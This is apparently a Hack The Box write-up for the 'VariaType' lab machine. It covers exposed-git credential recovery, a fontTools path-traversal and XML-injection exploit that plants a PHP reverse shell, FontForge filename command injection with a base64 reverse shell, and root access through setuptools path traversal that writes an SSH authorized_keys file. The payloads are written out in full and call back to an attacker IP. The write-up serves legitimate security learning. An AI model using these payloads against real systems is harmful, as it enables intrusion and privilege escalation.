# VariaType

<img width="100" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vtlogo.png" />

## Linux - Medium

## User Flag

### TCP Port Scan:

First, we run an Nmap scan on our target IP to identify which TCP ports are open.

`sudo nmap -sC -sV -p- 10.129.XXX.XXX -oN nmap_full.txt`

The results from the scan:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt1.png" />

```
┌──(kali㉿kali)-[~/HTB/Boxes/VariaType]
└─$ nmap -F 10.129.XXX.XXX
Starting Nmap 7.98 ( https://nmap.org ) at 2026-03-16 18:35 +0000
Nmap scan report for 10.129.XXX.XXX
Host is up (0.11s latency).
Not shown: 98 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 1.18 seconds
```

***

### Open ports:

| **Port** | **Service** |
|----------|-------------|
| **22**/tcp | ssh |
| **80**/tcp | http |

***

- This box

We then add the target IP to /etc/hosts so that we may access it by hostname:

`echo "10.129.XXX.XXX variatype.htb" | sudo tee -a /etc/hosts`

***

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt2.png" />

The main site appears to be --

***

- We look for virtual hosts on our domain using FFuF

```
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u http://10.129.XXX.XXX/ \
     -H "Host: FUZZ.variatype.htb" \
     -ac
```

**Results**:

```
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.10.49/
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
 :: Header           : Host: FUZZ.variatype.htb
 :: Follow redirects : false
 :: Calibration      : true
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

:: portal  [Status: 200, Size: 2494, Words: 445, Lines: 59, Duration: 109ms]
```

***

- We look for subdomains on our domain using FFuF

```
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u http://variatype.htb/FUZZ \
     -ac
```

```
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://variatype.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

:: services  [Status: 200, Size: 3339, Words: 548, Lines: 84, Duration: 112ms]
```

***

- We look for subdomains on our domain using FFuF for the virtual host we discovered:

```
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u http://portal.variatype.htb/files/FUZZ \
     -ac
```

```
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://portal.variatype.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/common.txt
 :: Follow redirects : false
 :: Calibration      : true
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

.git/index              [Status: 200, Size: 137, Words: 2, Lines: 2, Duration: 119ms]
.git                    [Status: 301, Size: 169, Words: 5, Lines: 8, Duration: 117ms]
.git/logs/              [Status: 403, Size: 153, Words: 3, Lines: 8, Duration: 121ms]
.git/config             [Status: 200, Size: 143, Words: 14, Lines: 9, Duration: 121ms]
.git/HEAD               [Status: 200, Size: 23, Words: 2, Lines: 2, Duration: 121ms]
files                   [Status: 301, Size: 169, Words: 5, Lines: 8, Duration: 108ms]
index.php               [Status: 200, Size: 2494, Words: 445, Lines: 59, Duration: 110ms]
```

- From this we find that the github files appear to be publically accessible.

- We then create a virtual environment to install `git-dumper` to be able to clone the github repository for the website.

```
python3 -m venv github-env
source github-env/bin/activate
pip install git-dumper
git-dumper http://portal.variatype.htb/ ./portal-git
```

- From looking through the github repository, we find some credentials: '`gitbot:G1tB0t_Acc3ss_2025!`'

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt3.png" />

- We use the credentials to log into the portal:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt4.png" /> 

***

- We do some research and find [CVE-2025-66034](https://github.com/advisories/GHSA-768j-98cg-p3fv). 

>[!NOTE]
> **CVE-2025-66034** is a vulnerability in the `fontTools` library, specifically in its `varLib` module used for building variable fonts. The flaw arises from improper handling of `.designspace` files, which are XML-based configuration files that define how multiple font masters (e.g., light and regular weights) are interpolated to generate a single variable font.
> ## How the Vulnerability Works
> ### Unsanitized Filename Handling
>Inside a `.designspace` file, the `<variable-fonts>` section contains a `<variable-font>` element with a `filename` attribute. This attribute specifies the output file name for the generated variable font. The vulnerable code in `fontTools/varLib/__init__.py` directly concatenates this filename with an output directory without any validation:
> ```
> filename = vf.filename   # from XML, attacker-controlled
> output_path = os.path.join(output_dir, filename)
> vf.save(output_path)      # writes file
> ```
> Because `filename` can contain path traversal sequences like `../`, an attacker can force the library to write the output file to any location on the filesystem where the process has write permissions. For example, setting `filename="../../../../var/www/html/shell.php`" would place a file in the web root.
> ### XML Injection via <labelname>
> The `.designspace` format also allows `<labelname>` elements inside axes, instances, etc., which are used for multilingual labels. These elements can contain arbitrary text, including CDATA sections. The vulnerable library copies these labels directly into the generated font file without proper escaping or sanitization. By injecting malicious code (e.g., PHP `<?php system($_GET['cmd']); ?>`) inside a `<labelname>`, an attacker can embed executable content into the output file.
> ### Combined Attack
> By crafting a `.designspace` file that:
> - Uses a path‑traversal payload in the `filename` attribute to target a web‑accessible directory.
> - Injects a web shell or reverse shell code inside a `<labelname>` element.
> - Includes valid master font files (to pass basic validation).
> When the server processes this file with `fonttools varLib`, the library writes the shell to the attacker‑chosen location with the malicious payload embedded. If the written file has a `.php` extension and the web server executes PHP, the attacker can then access the URL to trigger the shell and achieve remote code execution.

- Once we find the abosolute path: `/var/www/portal.variatype.htb/public/files/FILENAME`.

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt5.png" />

```
<?xml version='1.0' encoding='UTF-8'?>
  <designspace format="5.0">
    <axes>
      <axis tag="wght" name="Weight" minimum="100" maximum="900" default="400">
        <labelname xml:lang="en"><![CDATA[<?php system("bash -c 'bash -i >& /dev/tcp/10.10.14.25/4444 0>&1'"); ?>]]></labelname>
      </axis>
    </axes>
    <sources>
      <source filename="source-light.ttf">
       <location><dimension name="Weight" xvalue="100"/></location>
     </source>
     <source filename="source-regular.ttf">
       <location><dimension name="Weight" xvalue="400"/></location>
     </source>
   </sources>
   <variable-fonts>
     <variable-font name="Shell" filename="/var/www/portal.variatype.htb/public/files/shell1">
       <axis-subsets><axis-subset name="Weight"/></axis-subsets>
     </variable-font>
   </variable-fonts>
 </designspace>

```

***

- Once we navigate to our uploaded file, it triggers the payload.
<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt6.png" />

***

- Once we upload our malicious designspace file and view with `view.php`, it triggers the remote code and throws us a shell at our netcat listener.

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt7.png" />

***

- Within the home directory we find user `steve`
- With our shell access we begin to enumerate the system. By enumerating files and processes owned by `steve`, we discovered a backup script `/opt/process_client_submissions.bak` owned by user `steve`.
- The script monitors `/var/www/portal.variatype.htb/public/files` and processes files (including `.zip`) using FontForge
- It enforces strict filename regex but does not sanitize the filname when passed to FontForge.

```
www-data@variatype:~$ cat /opt/process_client_submissions.bak
#!/bin/bash
#
# Variatype Font Processing Pipeline
# Author: Steve Rodriguez <steve@variatype.htb>
# Only accepts filenames with letters, digits, dots, hyphens, and underscores.
#

set -euo pipefail

UPLOAD_DIR="/var/www/portal.variatype.htb/public/files"
PROCESSED_DIR="/home/steve/processed_fonts"
QUARANTINE_DIR="/home/steve/quarantine"
LOG_FILE="/home/steve/logs/font_pipeline.log"

mkdir -p "$PROCESSED_DIR" "$QUARANTINE_DIR" "$(dirname "$LOG_FILE")"

log() {
    echo "[$(date --iso-8601=seconds)] $*" >> "$LOG_FILE"
}

cd "$UPLOAD_DIR" || { log "ERROR: Failed to enter upload directory"; exit 1; }

shopt -s nullglob

EXTENSIONS=(
    "*.ttf" "*.otf" "*.woff" "*.woff2"
    "*.zip" "*.tar" "*.tar.gz"
    "*.sfd"
)

SAFE_NAME_REGEX='^[a-zA-Z0-9._-]+$'

found_any=0
for ext in "${EXTENSIONS[@]}"; do
    for file in $ext; do
        found_any=1
        [[ -f "$file" ]] || continue
        [[ -s "$file" ]] || { log "SKIP (empty): $file"; continue; }

        # Enforce strict naming policy
        if [[ ! "$file" =~ $SAFE_NAME_REGEX ]]; then
            log "QUARANTINE: Filename contains invalid characters: $file"
            mv "$file" "$QUARANTINE_DIR/" 2>/dev/null || true
            continue
        fi

        log "Processing submission: $file"

        if timeout 30 /usr/local/src/fontforge/build/bin/fontforge -lang=py -c "
import fontforge
import sys
try:
    font = fontforge.open('$file')
    family = getattr(font, 'familyname', 'Unknown')
    style = getattr(font, 'fontname', 'Default')
    print(f'INFO: Loaded {family} ({style})', file=sys.stderr)
    font.close()
except Exception as e:
    print(f'ERROR: Failed to process $file: {e}', file=sys.stderr)
    sys.exit(1)
"; then
            log "SUCCESS: Validated $file"
        else
            log "WARNING: FontForge reported issues with $file"
        fi

        mv "$file" "$PROCESSED_DIR/" 2>/dev/null || log "WARNING: Could not move $file"
    done
done

if [[ $found_any -eq 0 ]]; then
    log "No eligible submissions found."
fi
```

***

- Looking up [CVE-2024-25081](https://nvd.nist.gov/vuln/detail/CVE-2024-25081)
- We find that command injection within FontForge's Splinefront parsing - a filename containing shell subshell syntax (e.g., `$(command)`) gets executed when FontForge opens the file.
-  Created a zip file with a malicious filename:

```
$(echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4yNS81NTU1IDA+JjEK | base64 -d | bash)
```

- This base64 decodes to a reverse shell for our listener on port 5555.
- Wrote a Python script make_zip.py that generates a zip archive containing a dummy file with that name.
- Downloaded the zip to the target via wget from our local HTTP server.
- The cron job (running as steve) processed the zip, and the malicious filename triggered the command injection, giving us a reverse shell as steve.
- With that we can go to our user home directory and `cat` the `user.txt` user flag.

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt8.png" />

- Running `sudo -l` with our new user access, we see the processes our user can run with `sudo`.
- We see:

```
(root) NOPASSWD: /usr/bin/python3 /opt/font-tools/install_validator.py *
```

- Meaning that user `steve` can run this script as a `super user`.

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt9.png" />

- We then inspect the script to gather more information:

```
#!/usr/bin/env python3
"""
Font Validator Plugin Installer
--------------------------------
Allows typography operators to install validation plugins
developed by external designers. These plugins must be simple
Python modules containing a validate_font() function.

Example usage:
  sudo /opt/font-tools/install_validator.py https://designer.example.com/plugins/woff2-check.py
"""

import os
import sys
import re
import logging
from urllib.parse import urlparse
from setuptools.package_index import PackageIndex

# Configuration
PLUGIN_DIR = "/opt/font-tools/validators"
LOG_FILE = "/var/log/font-validator-install.log"

# Set up logging
os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(message)s',
    handlers=[
        logging.FileHandler(LOG_FILE),
        logging.StreamHandler(sys.stdout)
    ]
)

def is_valid_url(url):
    try:
        result = urlparse(url)
        return all([result.scheme in ('http', 'https'), result.netloc])
    except Exception:
        return False

def install_validator_plugin(plugin_url):
    if not os.path.exists(PLUGIN_DIR):
        os.makedirs(PLUGIN_DIR, mode=0o755)

    logging.info(f"Attempting to install plugin from: {plugin_url}")

    index = PackageIndex()
    try:
        downloaded_path = index.download(plugin_url, PLUGIN_DIR)
        logging.info(f"Plugin installed at: {downloaded_path}")
        print("[+] Plugin installed successfully.")
    except Exception as e:
        logging.error(f"Failed to install plugin: {e}")
        print(f"[-] Error: {e}")
        sys.exit(1)

def main():
    if len(sys.argv) != 2:
        print("Usage: sudo /opt/font-tools/install_validator.py <PLUGIN_URL>")
        print("Example: sudo /opt/font-tools/install_validator.py https://internal.example.com/plugins/glyph-check.py")
        sys.exit(1)

    plugin_url = sys.argv[1]

    if not is_valid_url(plugin_url):
        print("[-] Invalid URL. Must start with http:// or https://")
        sys.exit(1)

    if plugin_url.count('/') > 10:
        print("[-] Suspiciously long URL. Aborting.")
        sys.exit(1)

    install_validator_plugin(plugin_url)

if __name__ == "__main__":
    if os.geteuid() != 0:
        print("[-] This script must be run as root (use sudo).")
        sys.exit(1)
    main()
```

- After reading through the script we are supposed to alerted to use from this line:

```
from setuptools.package_index import PackageIndex
```

- This should have us doing research on vulnerabilites from this package, and look into: `CVE-2025-47273`, a path traversal vulnerability in Python's `setuptools` library (specifically in `PackageIndex.download`). Here's how it works and how we used it to gain root access:

>[!NOTE]
> - In versions of `setuptools` before 78.1.1, the `PackageIndex.download()` function mishandles URL‑encoded characters (like `%2F` for `/`) when constructing the local filename.
> - Normally, when downloading a file, the library sanitizes the URL and saves the file inside a designated directory (here `/opt/font-tools/validators`/). However, if the URL contains `%2F`, the library decodes it after the initial path sanitization. This turns %2F into an actual slash, allowing the filename to escape the intended directory and become an absolute path.
> - Because the `install_validator.py` script runs with `sudo` (as root), any file written by the download will be written with root privileges, anywhere on the filesystem.

***

- We generate an SSH keypair on our kali machine:

```
ssh-keygen -t ed25519 -f /tmp/rootkey -N ""
```

- This creates /tmp/rootkey (private) and /tmp/rootkey.pub (public).

***

- Set up a simple HTTP server that always serves the public key:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt10.png" />

```
import http.server
import socketserver

PORT = 8888
PUBKEY_FILE = "/tmp/rootkey.pub"

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header('Content-type', 'text/plain')
        self.end_headers()
        with open(PUBKEY_FILE, 'rb') as f:
            self.wfile.write(f.read())

with socketserver.TCPServer(("", PORT), Handler) as httpd:
    print("Serving at port", PORT)
    httpd.serve_forever()
```

Run it on Kali: `python3 serve.py`

***

- Craft the malicious URL that exploits the path traversal:

```
http://10.10.14.25:8888/%2Froot%2F.ssh%2Fauthorized_keys
```

- %2F is the URL encoding for `/`. After decoding, the path becomes `/root/.ssh/authorized_keys`.
- The library will attempt to save the file as /root/.ssh/authorized_keys directly, ignoring the plugin directory.

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt11.png" />

***

- Execute the sudo command from our `steve` shell:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt12.png" />

```
sudo /usr/bin/python3 /opt/font-tools/install_validator.py "http://10.10.14.25:8888/%2Froot%2F.ssh%2Fauthorized_keys"
```

The script downloads the key and, due to the vulnerability, writes it exactly to `/root/.ssh/authorized_keys`.

***

- SSH into the machine as root using the private key where we can then get the root flag:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vt13.png" />

```
ssh -i /tmp/rootkey root@variatype.htb
```

***

- This works because the vulnerability bypasses the intended directory restriction, allowing absolute path writes.
- Writing to `/root/.ssh/authorized_keys` gives us passwordless SSH access as root.
- The `install_validator.py` script is specifically allowed via `sudo` without a password, making this a clean privilege escalation.

***

### This completes the box!

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/VariaType/images/vtclear.png" />
